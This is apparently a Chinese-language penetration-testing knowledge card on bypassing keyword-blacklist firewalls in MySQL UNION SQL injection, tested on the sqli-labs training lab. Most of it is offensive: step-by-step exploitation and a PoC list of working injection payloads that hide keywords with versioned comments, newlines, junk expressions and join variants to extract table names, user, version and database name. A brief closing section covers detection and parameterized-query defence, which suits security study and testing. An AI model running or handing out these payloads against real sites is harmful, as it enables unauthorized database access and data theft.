---
id: web-generic-sqli-mysql-union-syntax-mutation-bypass
title: MySQL 联合注入语法变形合集：group by 判列、版本注释/中文内敛/注释换行替代空格、辣鸡数据与 distinct/all/join/\N/{}/反引号变形、系统函数别名
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-union-syntax-mutation-bypass
tags:
- sqli
- mysql
- union
- waf-bypass
- inline-comment
- keyword-mutation
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V935
  verified_at: '2026-11-17T23:53:28+08:00'
  notes: 已对照原文与23张关键截图（01-10、11-14、15-27）核对：group by 判列报错、%0a/中文内敛/辣鸡数据/distinct/all/join/\N/反引号/%23koo/3e0from/FROM{x}/rlike、concat与concat_ws、current_user/name_const(version)/database内敛等 payload 与原图回显一致（Less-2，表名 challenges,emails,referers,uagents,users）。与 union-seven-step-extraction（标准七步）、versioned-comment-newline-tamper（sqlmap tamper 单案例）等候选为 related 非同链，dedup_review 成立。测试环境版本 MySQL 5.5.29 非受影响区间，affected_versions 已清空。未实测复现。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-union-syntax-mutation-bypass/
draft: false
kb_aliases:
- union select 变形
- group by 判列数
- 内敛注释绕过
- 中文内敛注释
- 注释换行替代空格
- 辣鸡数据 union
- 系统函数别名
- union all join 子查询
- MySQL 关键字变形
---

## 一句话结论

当 WAF 按"关键字+空白"黑名单拦截 MySQL 联合注入时，只要注入点本身可回显，同一语义可以用多种语法等价形式重建：`order by` 被拦就用 `group by N` 判列数；空格被拦就用版本注释 `/*!50000group*/`、中文内敛 `/*", 1 我S "*/`、注释换行 `union -- hex()%0a select`、`%23koo*/*bar%0D%0Aselect%23koo%0D%0A`、`!!!` 或 `(Select 0xA*10)` 等"辣鸡数据"充当分隔；`union select` 还可变形为 `union distinct/all`、`union(select...)`、`join` 子查询、`\N` 或 `{}` 拼接；`group_concat` 可用 `concat+limit`/`concat_ws` 替代，`user()/version()/database()` 也有等价别名写法。

## 原理

- **先判列数**：`ORDER BY 4` 报错可用于猜列；`order` 被黑名单拦截时用 `GROUP BY 4`，报 `Unknown column '4' in 'group statement'` 同样能确定列数上界；`group` 也可写进版本注释 `/*!50000group*/ by 4`。
- **空格/关键字的等价空白**：MySQL 词法允许注释与换行替代空白；`/*!NNNNN ... */` 是版本注释（版本≥NNNNN 时执行内部内容），数字可在 10000~50000 间 fuzzing 以匹配目标版本；注释里还可塞中文/任意字符串（`/*", 1 我S "*/`）骗过基于字符串特征扫描的 WAF。`-- hex()%0a`、`#`+`%0D%0A` 等注释换行同样把 `union`、`select` 拆开。
- **"辣鸡数据"改变词法环境**：`and (select 1)=(Select 0xA*10)+UnIoN+SeLeCT+...` 先制造一个恒真/恒假的比较表达式再拼接（0xA*10 为大数），`and .1union all(...)` 用 `.1` 数值字面量紧邻关键字，使 WAF 的 `union\s+select` 正则失配，MySQL 仍能解析。
- **union 的等价修饰**：`union distinct`/`union distinctrow` 去重（可用 `/*!50000distinct*/` 内敛）、`union all` 不去重、`union(select ...)` 括号包裹、`union select *FrOm(SeLeCt 1)a JOIN (SeLeCt 2)b JOIN (子查询)c` 用 join 派生表放数据、`\N`/`@`/反引号/`{}` 等特殊符号打断关键字。
- **取数函数替代**：`group_concat` 一次带多行；被过滤时 `concat(column)+limit 0,1` 逐行走、`concat_ws('@',...)separator '<br>'` 分段展示；`from` 可用科学计数法 `3e0from`、`{}`（`FROM{x information_schema.tables}`）、反引号、`/**/` 内敛变形。
- **系统函数别名**：`user()` 可写 `current_user`、`user/**/(/**/)`、`user-- (1)%0a()`；`version()` 可用 `name_const(version(),1)` 制造 `Duplicate column name '版本'` 回显；`database()` 可 `database/*!12345()*/`、`convert(database/*!44444(*/),binary)`；比较符 `like` 被拦可用 `rlike`。
- **参数污染配合**：同一参数名重复传（`uid=1&id=-2`）或 `id=-1+div+0` 等算术恒等式改变服务端取值，配合上述变形绕过基于单参数值的检测。

## 触发条件

- MySQL 5.x（原文测试 MySQL 5.5.29、PHP 5.6.9），注入点有联合查询回显位（或至少可观察报错/页面差异）。
- WAF/过滤基于关键字与空白的字符串黑名单，未做 SQL 语义解析；未禁用版本注释或注释换行。
- 应用未对 `union`/`select` 类请求做二次语义校验，原查询可被注释闭合。

## 利用步骤

1. 判列数：`?id=1 order by 4--+` 正常、`order by 5` 报错即 4 列；`order` 被拦用 `?id=1 group by 4--+`（报 `Unknown column '4' in 'group statement'`）或 `/*!50000group*/ by 4`。
2. 选一种"空格/关键字"变形组合打开注入：如 `?id=-1 union -- hex()%0a select 1,group_concat(table_name),3 from information_schema.tables where table_schema="security"--+`。
3. 若 `concat`/`from` 等仍被拦，叠加：`union/*", 1 我S "*/select/*", 2 AS "*/1,group_concat(table_name),3 ...`、`3e0from`、`FROM{x ...}`、`/*!50000~3*/`。
4. 数据带出：`group_concat` 被拦改 `concat(table_name)+limit 0,1` 或 `concat_ws('@',table_name)separator '<br>'`。
5. 系统信息：`current_user`、`name_const(version(),1),name_const(version(),1))x`、`convert(database/*!44444(*/),binary)` 等别名探测。
6. 多次失败时换辣鸡数据/修饰词：`and (select 1)=(Select 0xA*10)+UnIoN+SeLeCT+...`、`union distinct select ...`、`union all(select@1,...)`、`union(select@`id`,2,(/*!50000select*/(table_name)from ...))`、`\N`、`%23koo*/*bar%0D%0Aselect%23koo%0D%0A`。

## PoC

原文在 sqli-labs Less-2 实测（MySQL 5.5.29）：

```text
?id=1 group by 4--+                                   # Unknown column '4' in 'group statement'
?id=-1 union -- hex()%0a select 1,group_concat(table_name),3 from information_schema.tables where table_schema="security"--+
?id=-1 union/*", 1 我S "*/select/*", 2 AS "*/1,group_concat(table_name),3 from information_schema.tables where table_schema="security"--+
?id=-1 union distinct select 1,group_concat(table_name),3 from information_schema.tables where table_schema="security"--+
?id=-1 and .1union all(select@1,group_concat(table_name),/*!50000~3*/ from information_schema.tables where table_schema="security")--+
?id=-1 and (select 1)=(Select 0xA*10)+UnIoN+SeLeCT+1,group_concat(table_name),3 from information_schema.tables where table_schema="security"--+
?id=-1 union select *FrOm(SeLeCt 1)a JOIN (SeLeCt 2)b JOIN (SeLeCt table_name from information_schema.tables where table_schema="security" limit 1,1)c--+
?id=\Nunion(select 1,group_concat(table_name),\Nfrom information_schema.tables where table_schema="security")--+
?id=-1 union(select@`id`,2,(/*!50000select*/(table_name)from information_schema.tables where table_schema="security" limit 0,1))--+
?id=-1 union%23koo*/*bar%0D%0Aselect%23koo%0D%0A1,group_concat(@b:=`table_name`),3 from information_schema.tables where table_schema rlike "security"--+
?id=-2 union select .1,`concat`(table_name),3 from information_schema.tables where table_schema="security" limit 0,1--+
?id=-2 uniOn sEleCt 1,2,group_concat(`concat_ws`('@',table_name)separator '<br>') from information_schema.tables where table_schema="security"--+
?id=-2 union select 1,group_concat(table_name),3e0from information_schema.tables where table_schema="security"--+
?id=-2 union select 1,group_concat(table_name),3e0FROM{x information_schema.tables} where table_schema="security"--+
?id=-1 union select 1,current_user--+
?id=-1 union select 1,2,version()--+
?id=-1 union select 1,2,(database/*!12345()*/)--+
?id=-1 union select 1,2,convert(database/*!44444(*/),binary)--+
```

以上均在原文章截图中验证成功（`group by` 报错、表名 `challenges,emails,referers,uagents,users`、版本 `5.5.29-log` 等回显）。

## 变体与关联

- **版本注释 tamper 化**：把上述变形写进 sqlmap tamper（`union%0a/*!12345select*/`、`CONCAT%23%0a`）可自动化（已有 `web-generic-sqli-versioned-comment-newline-tamper-waf-bypass` 卡，本卡是手工变形全集）。
- **其它数据库**：MSSQL/PostgreSQL/Oracle 的注释、大小写、科学计数法副作用不同，可参照 `web-generic-sqli-mssql-scientific-notation-efrom-waf-bypass` 等。
- **参数污染**：配合 HPP（`uid=1&id=-2`）与 `div` 恒等式改变后端取值。

## 检测与防御

- **检测**：请求参数出现 `/*!`、`%0a`、`%0d`、`#` 注释、中文/随机字符串内敛、`union` 邻接非常规制字符（`.`、`\N`、`@`）、`group by N` 探测、`name_const(`、`rlike` 等特征；对同一参数重复出现做告警。
- **防御**：参数化查询从根上消除注入；WAF 做 SQL 语义解析而非关键字黑名单；禁用/规范化注释与特殊字符；限制数据库账号 `FILE` 等权限并关闭详细报错。
